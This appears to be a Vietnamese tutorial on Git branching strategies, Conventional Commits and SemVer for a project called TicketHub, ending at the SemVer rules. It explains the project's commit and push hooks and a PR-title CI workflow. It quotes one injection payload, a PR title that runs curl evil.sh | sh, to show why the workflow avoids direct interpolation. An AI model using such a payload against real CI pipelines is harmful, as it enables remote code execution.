# G1.03 — Chiến lược nhánh, Conventional Commits, Semantic Versioning

| | |
|---|---|
| **Mức** | 🟢 Cần ngay |
| **Thời lượng** | Đọc 60–75 phút · Luyện tập 1–1,5 giờ |
| **Cần biết trước** | [G1.01 Git cơ bản](01-git-co-ban.md) · [G1.02 Git nâng cao](02-git-nang-cao.md) (rebase, squash merge) · Đọc lại [ADR-0001](../../adr/0001-branching-strategy.md) |
| **Dùng cho** | **INF-02** (ADR-0001, hook, CI kiểm tiêu đề PR) · mọi story (đặt tên nhánh, commit, PR) · **DOC-02** CONTRIBUTING · **DOC-04** release `v0.1.0`, CHANGELOG |
| **Roadmap** | GĐ1 — Branching strategy (GitFlow, trunk-based), Conventional Commits, Semantic Versioning |

## Mục tiêu bài học

Học xong bài này, bạn **làm được**:

1. Giải thích vì sao nhánh sống lâu gây "địa ngục tích hợp", và **so sánh** GitFlow, GitHub Flow, trunk-based theo các tiêu chí cụ thể.
2. **Đọc và bảo vệ** ADR-0001 của TicketHub: bối cảnh nào dẫn tới quyết định, đánh đổi là gì, khi nào phải xem lại.
3. Viết commit message và tiêu đề PR đúng **Conventional Commits**, và **dự đoán** được hook `commit-msg`, `pre-push`, workflow `pr-title.yml` sẽ cho qua hay chặn (kể cả những chỗ script **không** kiểm được).
4. Tính **số phiên bản tiếp theo** theo SemVer từ danh sách commit kể từ tag trước, kể cả các trường hợp `0.y.z` và pre-release.
5. Đi trọn quy trình một story của TicketHub: **issue → nhánh → commit → PR → CI → squash merge → dọn dẹp**, biết mỗi bước có gì tự động kiểm tra.

## Bản đồ bài học

```
 1. Bài toán ──► 2. Chiến lược nhánh ──► 3. ADR-0001 và tên nhánh
                                                  │
 6. Quy trình một story ◄── 5. SemVer và tag ◄── 4. Conventional Commits (+ hook, CI)
        │
        ▼
 7. Luyện tập ──► 8. Áp dụng: DOC-02, DOC-04 ──► 9. Sai lầm ──► 10. Phỏng vấn ──► 11. Ôn tập
```

> 🛠️ Các kết quả "cho qua / chặn" trong bài được lấy từ việc chạy thật `scripts/check-commit-msg.sh` và `.githooks/pre-push` của TicketHub (trong một repo thử, có chép hai file này sang) trên Git 2.54.

---

## 1. Bài toán: Git cho công cụ, nhưng chưa cho cách dùng chung

### 1.1. Tình huống

Cuối M0, story **DOC-04** yêu cầu: đánh tag `v0.1.0`, tạo GitHub Release, viết `CHANGELOG.md`. Bạn mở `git log --oneline` và giả sử thấy:

```
a91c2e0 update
77b03d1 fix
c3e4f10 aaa
5d10b88 Seat stuff + fix readme + refactor
```

Ba câu hỏi không trả lời được:

1. **Bản này có gì mới cho người dùng?** Phải mở từng diff ra đọc.
2. **Số phiên bản nên là gì?** `0.1.1` hay `0.2.0` hay `1.0.0`? Không biết commit nào là tính năng, commit nào là sửa lỗi, có gì làm hỏng script cũ không.
3. **Commit nào sửa lỗi in sai chữ hàng?** Muốn cherry-pick sang nhánh release ([G1.02](02-git-nang-cao.md) mục 7) mà tìm không ra.

Cùng lúc, nhánh thì mỗi cái một kiểu: `hung-test`, `SEAT3`, `new-feature-final`, và có nhánh sống ba tuần, đến lúc gộp thì conflict cả chục file.

### 1.2. Cách ngây thơ và vì sao nó hỏng

"Cứ viết message cho rõ là được, không cần quy ước." Thực tế:

- "Rõ" của mỗi người mỗi khác, và của chính bạn lúc 23 giờ khác lúc 9 giờ sáng.
- **Máy không đọc được** câu tự do. Không thể tự sinh CHANGELOG, không thể tự tính phiên bản, không thể lọc `git log` theo loại thay đổi.
- Không ai kiểm tra, nên quy ước trôi dần. Sau 2 tuần là quay về "update".

Bài này đi qua ba lớp quy ước, mỗi lớp trả lời một câu hỏi, và cách TicketHub **cho máy kiểm tra** từng lớp:

| Câu hỏi | Quy ước | Máy kiểm tra ở TicketHub |
|---|---|---|
| Làm việc trên nhánh nào, sống bao lâu, gộp thế nào? | Chiến lược nhánh (ADR-0001) | Ruleset `protect-main`, hook `pre-push` |
| Mỗi thay đổi nói gì? | Conventional Commits | Hook `commit-msg`, workflow `pr-title.yml` |
| Bản phát hành tiếp theo đánh số gì? | Semantic Versioning | Tính từ Conventional Commits (DOC-04) |

---

## 2. Chiến lược nhánh

### 2.1. Vấn đề gốc: nhánh càng sống lâu, gộp càng đau

Hình dung hai người cùng viết một cuốn sách. Cách 1: mỗi người viết riêng một tháng rồi ghép. Đến lúc ghép mới phát hiện hai người đặt tên nhân vật khác nhau, chương 3 của người này mâu thuẫn chương 5 của người kia, phải sửa lại hàng chục trang. Cách 2: mỗi tối ghép bản thảo một lần. Mâu thuẫn được phát hiện khi mới là vài dòng.

Với code cũng vậy. Gọi d là số ngày một nhánh tách khỏi `main`:

- Số thay đổi trên `main` mà nhánh chưa thấy tăng theo d.
- Khả năng hai bên đụng cùng chỗ tăng **nhanh hơn** d, vì mỗi thay đổi bên này có thể đụng với bất kỳ thay đổi nào bên kia.
- Conflict lớn khó giải đúng, và lỗi logic khi gộp (hai thay đổi không đụng dòng nhưng mâu thuẫn ý, [G1.02](02-git-nang-cao.md) mục 2.2) càng khó phát hiện.

Hiện tượng này có tên là **integration hell** (địa ngục tích hợp). Mọi chiến lược nhánh là các cách khác nhau để cân giữa "tích hợp thường xuyên" và "giữ nhánh chính ổn định".

### 2.2. GitFlow (Vincent Driessen, 2010)

```
main      ●───────────────────●─────────────●──────   chỉ chứa bản đã phát hành (có tag)
           \                 / \           /
hotfix/0.1.1\               /   ●─────────●            sửa gấp từ main, gộp về CẢ main và develop
             \             /               \
release/0.2   \       ●───●                 \          ổn định bản sắp phát hành, chỉ sửa lỗi
               \     /     \                 \
develop    ●────●───●───●───●───●─────────────●─────   nhánh tích hợp, sống mãi
                 \     /
feature/x         ●───●                                tính năng, tách từ develop
```

Một vòng phát hành, từng bước:

1. Tính năng làm trên `feature/*`, tách từ `develop`, xong thì gộp về `develop`.
2. Đủ tính năng cho bản 0.2: tách `release/0.2` từ `develop`. Từ giờ chỉ sửa lỗi trên nhánh này, `develop` tiếp tục nhận tính năng cho bản sau.
3. Phát hành: gộp `release/0.2` vào `main`, gắn tag `v0.2.0`, **và** gộp ngược về `develop` (để các bản sửa lỗi không bị mất).
4. Lỗi gấp trên bản đã phát hành: `hotfix/0.2.1` tách từ `main`, sửa, gộp vào `main` (tag `v0.2.1`) **và** vào `develop`.

| Ưu | Nhược |
|---|---|
| Hợp khi phải **duy trì nhiều bản đã phát hành** (app cài trên máy khách, thư viện) và có lịch release cố định | Hai nhánh sống mãi + nhiều nhánh trung hạn, gộp hai chiều, dễ quên gộp ngược |
| Bản đang ổn định (`release/*`) tách khỏi việc đang làm (`develop`) | Code mới chỉ tới `main` sau cả chu kỳ release, phản hồi chậm |
| Quy trình rõ ràng, có tên cho từng loại việc | Nhiều merge commit, lịch sử khó đọc |

Năm 2020, chính tác giả thêm ghi chú vào đầu bài viết gốc: với phần mềm **phát hành liên tục** (như web app), nên dùng quy trình đơn giản hơn như GitHub Flow thay vì GitFlow.

### 2.3. GitHub Flow

Một nhánh sống lâu duy nhất: `main`, luôn deploy được. Mỗi việc làm trên một nhánh ngắn, mở Pull Request, CI và review xong thì gộp vào `main` và xóa nhánh. Đơn giản đến mức chỉ có chừng ấy luật.

### 2.4. Trunk-based development

"Trunk" (thân cây) là nhánh chính. Mọi người tích hợp vào trunk **ít nhất mỗi ngày một lần**. Có hai biến thể:

1. **Commit thẳng lên trunk** (team nhỏ, kỷ luật cao, có test tự động rất tốt).
2. **Nhánh rất ngắn** (vài giờ tới một hai ngày) + PR. Biến thể này về hình dạng giống GitHub Flow; điểm khác là **nhấn mạnh độ ngắn**.

Câu hỏi tự nhiên: tính năng làm một tuần thì sao, không lẽ gộp code dở vào `main`? Có hai kỹ thuật:

- **Feature flag:** gộp code dở vào `main` nhưng **tắt** bằng một cờ cấu hình, người dùng chưa thấy ([G6.06](../gd6-devops/06-chien-luoc-deploy.md)).
- **Chia story nhỏ** sao cho mỗi phần đều có giá trị và chạy được. Đây chính là lý do backlog TicketHub giới hạn story ở 1–8 SP.

Nghiên cứu của nhóm DORA, tổng hợp trong sách *Accelerate* (Forsgren, Humble, Kim, 2018), thấy các team hiệu quả cao thường có ít nhánh đang hoạt động và nhánh sống rất ngắn (dưới một ngày) trước khi gộp vào trunk. Đó là tương quan quan sát được, không phải định luật, nhưng khớp với lập luận ở mục 2.1.

### 2.5. Đặt lên bàn cân

| | GitFlow | GitHub Flow | Trunk-based |
|---|---|---|---|
| Nhánh sống lâu | `main`, `develop` (+ `release/*`) | `main` | `main` |
| Độ dài nhánh tính năng | Ngày đến tuần | Ngày | Giờ đến 1–2 ngày |
| Tần suất tích hợp | Theo tính năng | Mỗi PR | Hằng ngày trở lên |
| Duy trì nhiều bản phát hành | ✅ Tự nhiên | ❌ Phải tự thêm nhánh release | ❌ Phải tự thêm nhánh release |
| Phụ thuộc CI/test tự động | Vừa | Cao | **Rất cao** |
| Hợp với | App cài đặt, thư viện, release theo đợt | Web/SaaS, team vừa | Web/SaaS, deploy liên tục |

> 💬 **Nói thật:** tranh luận "GitFlow hay trunk-based" trên mạng hay bị đẩy thành chuyện đúng sai. Thật ra mỗi cách trả lời một bối cảnh khác. Câu hỏi đúng là: "**Bối cảnh của mình** là gì: mấy người, phát hành thế nào, có phải giữ bản cũ không, CI mạnh tới đâu?" Đó chính là cách ADR-0001 được viết.

---

## 3. ADR-0001 của TicketHub, đọc như một bài phân tích

### 3.1. Bối cảnh dẫn tới quyết định

[ADR-0001](../../adr/0001-branching-strategy.md) (ADR là "Architecture Decision Record", văn bản ghi một quyết định và lý do, [G3.10](../gd3-thiet-ke/10-adr-design-doc.md)) liệt kê các ràng buộc **có thật** của project:

| Ràng buộc | Hệ quả cho việc chọn chiến lược |
|---|---|
| Một người làm, sprint 2 tuần, nhưng muốn luyện quy trình như team | Cần quy trình nhẹ nhưng có PR và review |
| Ruleset `protect-main`: bắt buộc PR, bắt buộc CI `Build & verify (JDK 25)`, lịch sử thẳng, chặn force-push và xóa nhánh | Không commit thẳng lên `main` được; không có merge commit |
| Repo chỉ cho squash merge và rebase merge | Gộp kiểu GitFlow (merge commit hai chiều) không làm được |
| Story nhỏ, 1–8 SP | Nhánh ngắn là khả thi |
| Chưa deploy, chưa phải giữ nhiều bản phát hành | Không cần `develop`, `release/*` |
| Cần lịch sử dễ đọc để tự sinh CHANGELOG, đánh số SemVer | Cần quy ước commit máy đọc được |

### 3.2. Ba phương án và kết luận

- **GitFlow:** loại. Quá nặng cho một người và sản phẩm chưa phát hành; mâu thuẫn với "linear history".
- **Trunk-based thuần (commit thẳng):** loại. Không có PR nên không có bước tự review, CI chạy **sau khi** code đã vào `main`; và ruleset chặn push thẳng.
- **Trunk-based với nhánh ngắn + PR + squash merge (GitHub Flow):** **chọn**.

ADR ghi cả **giá phải trả** của lựa chọn: commit trung gian trên nhánh bị gộp mất (vẫn xem được trong PR); cần kỷ luật giữ nhánh ngắn; hook nằm ở máy cá nhân nên phải tự bật; không có nhánh để chuẩn bị release dài ngày (nếu cần sẽ dùng `release/x.y` tạm thời và viết ADR mới). Và điều kiện **xem lại** quyết định: khi có từ 3 người trở lên, hoặc phải duy trì nhiều bản phát hành song song.

Một ADR tốt không chỉ nói "chọn gì" mà nói "**khi nào thì lựa chọn này hết đúng**". Đó là điều đáng học nhất từ ADR-0001.

### 3.3. Các quy tắc đi kèm, và vì sao

| Quy tắc trong ADR | Vì sao (nối với bài trước) |
|---|---|
| Mỗi nhánh một story, sống tối đa **3 ngày** | Mục 2.1: nhánh ngắn thì conflict nhỏ |
| Tạo nhánh từ `main` mới nhất | Bắt đầu từ chỗ càng gần `main` càng ít phải rebase |
| Cập nhật nhánh bằng `git rebase main`, không merge `main` vào nhánh | Nhánh thẳng, dễ review từng commit ([G1.02](02-git-nang-cao.md) mục 4.6) |
| Squash merge, tiêu đề PR thành commit trên `main` | Mỗi story một commit, revert một story là revert một commit ([G1.02](02-git-nang-cao.md) mục 10) |
| Nhánh tự xóa sau khi merge | Không tích tụ nhánh chết trên GitHub |

### 3.4. Tên nhánh và hook `pre-push`

Quy ước: `<type>/<STORY-ID>-<mô-tả-ngắn>`, ví dụ `feat/SEAT-03-hold-seat-ttl`. Đọc file `.githooks/pre-push` từng phần:

```bash
pattern='^(feat|fix|docs|refactor|test|perf|build|ci|chore)/[A-Z]+-[0-9]+-[a-z0-9]+(-[a-z0-9]+)*$'
zero=0000000000000000000000000000000000000000

# git truyền vào mỗi dòng: <local ref> <local sha> <remote ref> <remote sha>
while read -r _local_ref local_sha remote_ref _remote_sha; do
  [[ "$local_sha" == "$zero" ]] && continue          # đang xóa nhánh trên remote
  [[ "$remote_ref" == refs/heads/* ]] || continue    # bỏ qua tag
  branch=${remote_ref#refs/heads/}
  [[ "$branch" == "main" ]] && continue              # main do ruleset trên GitHub bảo vệ
  ...
```

- **Git gọi hook thế nào?** Trước khi gửi dữ liệu, `git push` chạy `.githooks/pre-push` (nhờ `core.hooksPath`), đưa vào **stdin** mỗi ref sắp đẩy một dòng gồm bốn trường. Hook thoát khác 0 thì `push` bị hủy.
- **Mã toàn số 0** ở `local sha` nghĩa là "xóa ref này trên remote" (`git push origin --delete x`). Xóa thì không cần kiểm tên.
- **Tag bị bỏ qua**, nên `git push origin v0.1.0` không bị chặn.
- Hook kiểm **tên nhánh trên remote** (`remote_ref`), tức tên mà GitHub sẽ thấy.

Đọc biểu thức chính quy (regex):

```
^(feat|fix|docs|refactor|test|perf|build|ci|chore)   loại: một trong 9 từ
/                                                    dấu gạch chéo
[A-Z]+-[0-9]+                                        STORY-ID: chữ HOA, gạch ngang, số   (SEAT-03, INF-02, LEARN-01)
-[a-z0-9]+(-[a-z0-9]+)*$                             mô tả: ít nhất một từ, chữ thường/số, nối bằng "-"
```

Kết quả chạy thật hook với từng tên (giả lập dòng stdin mà Git đưa vào):

| Tên nhánh | Kết quả | Lý do |
|---|---|---|
| `feat/SEAT-03-hold-seat-ttl` | ✅ qua | |
| `fix/SEAT-04-double-confirm` | ✅ qua | |
| `docs/LEARN-01-lesson-pack` | ✅ qua | ID không bắt buộc là story trong backlog, chỉ cần đúng dạng |
| `chore/INF-06-project-board` | ✅ qua | |
| `main` | ✅ qua (bỏ qua) | Ruleset GitHub lo |
| tag `v0.1.0` | ✅ qua (bỏ qua) | Không phải `refs/heads/*` |
| `feature/SEAT-03-hold` | ❌ chặn | `feature` không phải loại hợp lệ |
| `feat/seat-03-hold` | ❌ chặn | ID phải viết HOA |
| `feat/SEAT-03` | ❌ chặn | Thiếu mô tả |
| `feat/SEAT-03-Hold-TTL` | ❌ chặn | Mô tả phải chữ thường |
| `feat/SEAT-03_hold_ttl` | ❌ chặn | Phải nối bằng `-`, không phải `_` |
| `hotfix/SEAT-04-x` | ❌ chặn | Không có loại `hotfix` (TicketHub không dùng GitFlow) |
| `style/INF-03-format`, `revert/SEAT-03-undo` | ❌ chặn | `style`, `revert` là loại **commit** hợp lệ nhưng **không** có trong danh sách loại **nhánh** |

Khi bị chặn, hook in ra (thật):

```
✗ Tên nhánh "feature/hold" sai quy ước.
  Định dạng: <type>/<STORY-ID>-<mô-tả-ngắn>
  Ví dụ:     feat/SEAT-03-hold-seat-ttl, fix/SEAT-04-double-confirm
  Đổi tên:   git branch -m <tên-mới>
error: failed to push some refs to '...'
```

Sửa: `git branch -m feat/SEAT-03-hold-seat-ttl` (đổi tên nhánh đang đứng), rồi push lại.

> ✅ **Tự kiểm tra 3.** (a) Vì sao hook cho qua tag nhưng vẫn cần ruleset trên GitHub để bảo vệ `main`? (b) Bạn đặt tên `refactor/DOM-05-split-cli-domain`. Qua không?
> <details><summary>Đáp án</summary>(a) Hook chạy trên máy bạn và bỏ qua được bằng <code>git push --no-verify</code> hoặc chỉ cần chưa bật <code>core.hooksPath</code>. Ruleset chạy trên server, không ai bỏ qua được. Hook là để báo lỗi <b>sớm</b> cho tiện, ruleset mới là hàng rào thật. (b) Qua: <code>refactor</code> có trong danh sách, <code>DOM-05</code> đúng dạng, mô tả chữ thường nối bằng <code>-</code>.</details>

---

## 4. Conventional Commits

### 4.1. Định dạng

Đặc tả Conventional Commits 1.0.0 (conventionalcommits.org):

```
<type>(<scope>): <mô tả>          ← dòng đầu (header)
                                   ← dòng trống
[thân: vì sao thay đổi]            ← body, tùy chọn
                                   ← dòng trống
[footer: Refs #12, BREAKING CHANGE: ...]   ← tùy chọn
```

| Phần | Luật (theo đặc tả) | Luật thêm của TicketHub (ADR-0001) |
|---|---|---|
| `type` | Bắt buộc. Đặc tả chỉ định nghĩa `feat`, `fix`; các loại khác được phép | Đúng 11 loại, **chữ thường** (mục 4.2) |
| `(scope)` | Tùy chọn, một danh từ chỉ phần code | Chữ thường, số, gạch ngang: `seat`, `booking`, `cli`, `seat-map`, `deps` |
| `!` | Đặt ngay trước `:` để báo thay đổi phá vỡ tương thích | Giữ nguyên |
| mô tả | Ngay sau `: ` | Tiếng Anh, **thể mệnh lệnh**, chữ đầu không viết hoa, không chấm cuối; cả dòng đầu ≤ **72 ký tự** |
| body | Tự do, cách header một dòng trống | Trả lời **vì sao**, không kể lại diff |
| footer | Dạng `Token: giá trị` hoặc `Token #giá trị` (kiểu git trailer). `BREAKING CHANGE: ...` phải viết HOA | `Refs #<issue>`, `BREAKING CHANGE: ...` |

Ví dụ đầy đủ:

```
feat(seat): add seat hold with TTL

Holds expire after 10 minutes so abandoned carts release seats
automatically. Expiry is checked on every command (lazy expiration)
because M0 has no background thread.

Refs #12
```

### 4.2. Các loại và ảnh hưởng tới phiên bản

| type | Khi nào | Ví dụ TicketHub | Ảnh hưởng SemVer |
|---|---|---|---|
| `feat` | Thêm khả năng **người dùng thấy được** | `feat(cli): add seat map command` | MINOR |
| `fix` | Sửa lỗi người dùng gặp | `fix(booking): reject confirm on expired hold` | PATCH |
| `perf` | Nhanh hơn, hành vi không đổi | `perf(seat): use heap for hold expiry` | PATCH (theo ADR-0001) |
| `refactor` | Đổi cấu trúc code, không đổi hành vi | `refactor(domain): extract SeatMap from Event` | — |
| `test` | Chỉ thêm/sửa test | `test(seat): cover concurrent hold on same seat` | — |
| `docs` | Tài liệu | `docs: add ADR-0001 branching strategy` | — |
| `style` | Định dạng, không đổi logic | `style: apply google-java-format` | — |
| `build` | Maven, dependency | `build(deps): bump picocli to 4.7.8` | — |
| `ci` | Workflow CI | `ci: cache maven repository` | — |
| `chore` | Việc vặt khác | `chore: add PR and issue templates` | — |
| `revert` | Hoàn tác commit trước | `revert: drop seat hold with TTL` | Tùy commit bị hoàn tác |
| `!` / `BREAKING CHANGE:` | Phá vỡ tương thích | `feat(cli)!: rename hold command to reserve` | MAJOR (khi đã ≥ 1.0.0) |

Hai chỗ hay phân vân:

- **`feat` hay `refactor`?** Hỏi: người dùng CLI có làm được điều gì **mới** không? Không thì không phải `feat`.
- **`fix` hay `test`?** Chỉ thêm test cho code vốn đã đúng là `test`. Sửa code vì test phát hiện lỗi là `fix`.

### 4.3. Viết dòng đầu tốt

**Mẹo thể mệnh lệnh:** dòng mô tả phải ghép được vào câu "*If applied, this commit will* ___". "If applied, this commit will **add seat hold with TTL**" ✔. "...will **added seat hold**" ✘. Đây cũng là văn phong Git tự dùng (`Merge branch ...`, `Revert "..."`).

| ❌ | Vấn đề | ✅ |
|---|---|---|
| `update code` | Không loại, không nói gì | `feat(seat): add seat hold with TTL` |
| `Fixed bug.` | Không loại, quá khứ, chấm cuối, không nói bug gì | `fix(booking): reject confirm on expired hold` |
| `feat: Added the new pricing policy for early bird customers and also refactored` | Hai ý, quá dài, quá khứ | `feat(pricing): add early bird pricing policy` + commit riêng `refactor(...)` |
| `fix(seat): fix bug` | Lặp chữ, không có thông tin | `fix(seat): print row letters after Z as AA` |
| `feat(seat): add hold (wip)` | Commit dở lên `main` | Không bao giờ lên `main`: TicketHub squash, chỉ tiêu đề PR lên `main` |

**Thân commit trả lời "vì sao".** Diff đã cho thấy "đổi gì". Thứ diff không nói được: vì sao chọn cách này, đã thử gì, ràng buộc nào. Sáu tháng sau, khi bạn chạy `git blame` vào một dòng lạ, thân commit là thứ duy nhất còn giữ lý do.

### 4.4. Máy kiểm tra thế nào: `scripts/check-commit-msg.sh`

Một script duy nhất dùng cho **cả hook lẫn CI**. Đọc từng phần:

```bash
# Dòng đầu tiên không rỗng và không phải comment của git
header=$(grep -v '^#' "$1" | sed '/^[[:space:]]*$/d' | head -n 1 | tr -d '\r')
```

Bỏ các dòng chú thích `#` (Git thêm khi mở editor), bỏ dòng trống, lấy dòng đầu, xóa `\r` (phòng file CRLF trên Windows). Chỉ **dòng đầu** được kiểm, body và footer không.

```bash
# Bỏ qua message do git tự sinh
if [[ "$header" =~ ^(Merge\ |Revert\ \"|fixup!\ |squash!\ |amend!\ ) ]]; then
  exit 0
fi
```

Cho qua message Git tự tạo: `Merge ...`, `Revert "..."` ([G1.02](02-git-nang-cao.md) mục 10), và `fixup!`/`squash!`/`amend!` của rebase tương tác ([G1.02](02-git-nang-cao.md) mục 5.3).

```bash
types='feat|fix|docs|style|refactor|perf|test|build|ci|chore|revert'
pattern="^(${types})(\([a-z0-9][a-z0-9-]*\))?!?: [^A-Z[:space:]].*[^.[:space:]]$"
max_length=72
```

Tách regex:

```
^(feat|fix|...|revert)          loại, chữ thường
(\([a-z0-9][a-z0-9-]*\))?       scope tùy chọn: bắt đầu bằng chữ thường/số, sau đó chữ thường/số/gạch ngang
!?                              dấu ! tùy chọn
: 
[^A-Z[:space:]]                 ký tự đầu mô tả: không viết HOA, không phải khoảng trắng
.*
[^.[:space:]]$                  ký tự cuối: không phải dấu chấm, không phải khoảng trắng
```

Kết quả chạy thật trên từng message:

| Dòng đầu | Kết quả | Vì sao |
|---|---|---|
| `feat(seat): add seat hold with TTL` | ✅ | |
| `feat(cli)!: rename hold command to reserve` | ✅ | `!` hợp lệ |
| `feat(seat-map): add legend` | ✅ | scope có gạch ngang |
| `docs: add ADR-0001 branching strategy` | ✅ | scope tùy chọn; chữ HOA ở giữa câu được phép |
| `feat: 2 seats per hold` | ✅ | chữ số đầu mô tả được phép |
| `update code`, `wip` | ❌ | không có loại |
| `Fixed bug.` | ❌ | |
| `feat(seat): Add seat hold` | ❌ | chữ đầu mô tả viết HOA |
| `feat(seat): add seat hold.` | ❌ | chấm cuối |
| `feat(seat): add hold ` (có dấu cách cuối) | ❌ | khoảng trắng cuối |
| `Feat(seat): add seat hold` | ❌ | loại phải chữ thường |
| `feat(SEAT): add seat hold` | ❌ | scope phải chữ thường |
| `feat(seat,booking): add hold` | ❌ | dấu phẩy không có trong scope |
| `feat(): add hold` | ❌ | scope rỗng |
| `feat (seat): add hold`, `feat(seat):add hold` | ❌ | sai khoảng trắng |
| `feature(seat): add hold` | ❌ | `feature` không phải loại |
| dòng đầu dài 72 ký tự | ✅ | |
| dòng đầu dài 73 ký tự | ❌ | `dòng đầu dài 73 ký tự (tối đa 72)` |
| `Merge branch 'main' into ...`, `Revert "feat(seat): ..."`, `fixup! feat(seat): ...` | ✅ | bỏ qua |

Và **những thứ script không kiểm được** (cũng chạy thật, đều ✅ qua):

| Dòng đầu | Vì sao lọt | Ai bắt? |
|---|---|---|
| `feat(seat): added seat hold` | Regex không hiểu ngữ pháp, không biết "thể mệnh lệnh" | Bạn, lúc tự review |
| `feat: thêm giữ ghế` | Regex không biết ngôn ngữ | Bạn |
| `feat(seat): add hold (#12)` | Hợp lệ về hình thức; nhưng `(#12)` là thứ GitHub tự thêm khi squash | Bạn: đừng tự viết số PR |
| `feat(seat): fix typo` | Sai loại (đây là `fix` hoặc `docs`) | Bạn |

Máy kiểm **hình thức**, người kiểm **nội dung**. Đừng coi "hook cho qua" là "message tốt".

Khi bị chặn, thông báo thật:

```
✗ Commit message không đúng Conventional Commits: sai định dạng

  Nhận được: "Added hold"

  Định dạng: <type>(<scope>): <mô tả>
    type : feat, fix, docs, style, refactor, perf, test, build, ci, chore, revert
    scope: tùy chọn, chữ thường, ví dụ seat, booking, cli
    mô tả: thể mệnh lệnh, không viết hoa chữ đầu, không có dấu chấm cuối
    dòng đầu tối đa 72 ký tự
  ...
```

Commit bị hủy, các file vẫn đang được stage nguyên vẹn. Gõ lại `git commit` với message đúng.

### 4.5. Ba lớp kiểm tra và vì sao cần đủ ba

```
  máy bạn                                     GitHub
  ───────                                     ──────
  git commit ──► hook commit-msg ──┐
                 (check-commit-msg.sh)        │
  git push ────► hook pre-push ────┼──► nhánh ──► PR ──► workflow pr-title.yml ──► squash merge ──► main
                 (tên nhánh)       │                     (check-commit-msg.sh       (tiêu đề PR
                                   │                      với TIÊU ĐỀ PR)            thành commit)
                                   │                     workflow ci.yml
                                   │                     (./mvnw verify)
  bỏ qua được bằng --no-verify ────┘                     không bỏ qua được: ruleset bắt buộc CI xanh
```

| Lớp | Bắt lỗi lúc | Bỏ qua được? | Kiểm cái gì |
|---|---|---|---|
| Hook `commit-msg` | Ngay khi commit | Có (`--no-verify`, hoặc chưa bật `core.hooksPath`) | Message từng commit trên nhánh |
| Hook `pre-push` | Khi push | Có | Tên nhánh |
| Workflow `pr-title.yml` | Khi mở/sửa PR | Không, nếu ruleset yêu cầu check này | **Tiêu đề PR** |

**Vì sao CI kiểm tiêu đề PR mà không kiểm từng commit?** Vì squash merge: commit trên nhánh **không bao giờ** lên `main`. Thứ lên `main` là **tiêu đề PR** cộng ` (#số PR)`. Nên tiêu đề PR mới là thứ phải đúng tuyệt đối. Hook `commit-msg` chủ yếu để bạn **tập thói quen** và để lịch sử nhánh trong PR dễ đọc.

Đọc `pr-title.yml`:

```yaml
on:
  pull_request:
    types: [opened, edited, reopened, synchronize]   # mở, sửa tiêu đề, mở lại, push thêm
...
      - name: Checkout script
        uses: actions/checkout@v7
        with:
          sparse-checkout: scripts                   # chỉ cần tải thư mục scripts, nhanh hơn
      # Tiêu đề đi qua biến môi trường, không chèn trực tiếp ${{ }} vào lệnh shell
      # (tránh script injection từ tiêu đề PR).
      - name: Check title
        env:
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: |
          printf '%s\n' "$PR_TITLE" > "$RUNNER_TEMP/pr-title.txt"
          bash scripts/check-commit-msg.sh "$RUNNER_TEMP/pr-title.txt"
```

Chi tiết bảo mật đáng học: nếu viết `run: echo "${{ github.event.pull_request.title }}"`, GitHub **thay chuỗi** tiêu đề vào script **trước khi** shell chạy. Một tiêu đề như `x"; curl evil.sh | sh; echo "` sẽ thành lệnh thật. Đưa qua biến môi trường thì shell coi nó là **dữ liệu**, không phải code. (Chi tiết về CI: [G1.05](05-ci.md).)

**Một kẽ hở nhỏ về độ dài:** CI kiểm tiêu đề PR **chưa có** ` (#NN)`, GitHub thêm phần đó khi squash. Tiêu đề 72 ký tự sẽ thành commit 77–78 ký tự trên `main`. Không có gì chặn, nhưng các công cụ hiển thị sẽ cắt bớt. Thói quen tốt: giữ tiêu đề PR ≤ 65 ký tự.

> ✅ **Tự kiểm tra 4.** (a) Bạn commit trên nhánh với `--no-verify` và message `wip`. PR của bạn có bị CI chặn không? (b) Tiêu đề PR là `Feat(seat): add hold`. Điều gì xảy ra?
> <details><summary>Đáp án</summary>(a) Không, vì CI chỉ kiểm tiêu đề PR; commit <code>wip</code> sẽ bị gộp mất khi squash. Nhưng người review PR vẫn thấy nó, nên dọn bằng rebase tương tác trước khi mở PR là tốt hơn. (b) Workflow <code>PR title</code> đỏ (<code>Feat</code> viết hoa). Sửa tiêu đề trên GitHub là đủ: sự kiện <code>edited</code> sẽ chạy lại workflow, không cần push gì.</details>

---

## 5. Semantic Versioning (SemVer)

### 5.1. Vấn đề: số phiên bản là một lời hứa

Bạn dùng thư viện picocli 4.7.7. Có bản 4.7.8. Có nên nâng cấp ngay không? Nếu số phiên bản đánh tùy hứng, bạn phải đọc hết ghi chú phát hành, hoặc nâng cấp rồi cầu may. SemVer biến số phiên bản thành **lời hứa máy đọc được** về tương thích.

Ví dụ đời thường: ổ cắm điện. Đổi bóng đèn cùng loại đui (PATCH): lắp vào là chạy. Thêm một ổ cắm USB trên cùng mặt (MINOR): thiết bị cũ vẫn cắm được, có thêm chỗ mới. Đổi chuẩn ổ cắm (MAJOR): mọi phích cũ phải thay.

### 5.2. Luật (SemVer 2.0.0)

```
MAJOR.MINOR.PATCH          ví dụ 2.4.1
```

| Tăng | Khi | Các số sau | Người dùng hiểu |
|---|---|---|---|
| **MAJOR** | Thay đổi **không tương thích ngược** với API công khai | MINOR, PATCH về 0 | "Nâng cấp phải sửa code/script của tôi" |
| **MINOR** | Thêm chức năng tương thích ngược (kể cả đánh dấu một thứ là deprecated) | PATCH về 0 | "Nâng cấp an toàn, có thêm đồ mới" |
| **PATCH** | Chỉ sửa lỗi tương thích ngược | | "Nên nâng cấp ngay" |

Các luật hay bị quên:

- **`0.y.z` là giai đoạn phát triển ban đầu:** "mọi thứ có thể thay đổi bất cứ lúc nào", API chưa được coi là ổn định. TicketHub đang ở đây (`0.1.0-SNAPSHOT` trong `pom.xml`).
- **Khi nào lên `1.0.0`?** Theo phần hỏi đáp của đặc tả: nếu phần mềm đã được dùng thật (production), có lẽ nó đã nên là 1.0.0.
- **Pre-release:** gạch ngang và các định danh, như `1.0.0-alpha`, `1.0.0-rc.1`. Có thứ tự **thấp hơn** bản chính thức cùng số.
- **Build metadata:** dấu cộng, như `1.0.0+20270301`. **Bị bỏ qua** khi so thứ tự.
- **Thứ tự** (ví dụ từ đặc tả): `1.0.0-alpha < 1.0.0-alpha.1 < 1.0.0-alpha.beta < 1.0.0-beta < 1.0.0-beta.2 < 1.0.0-beta.11 < 1.0.0-rc.1 < 1.0.0`. Định danh toàn số so như **số** (`beta.2 < beta.11`), không so như chuỗi.
- **Đã phát hành thì không sửa:** muốn sửa thì phát hành số mới.

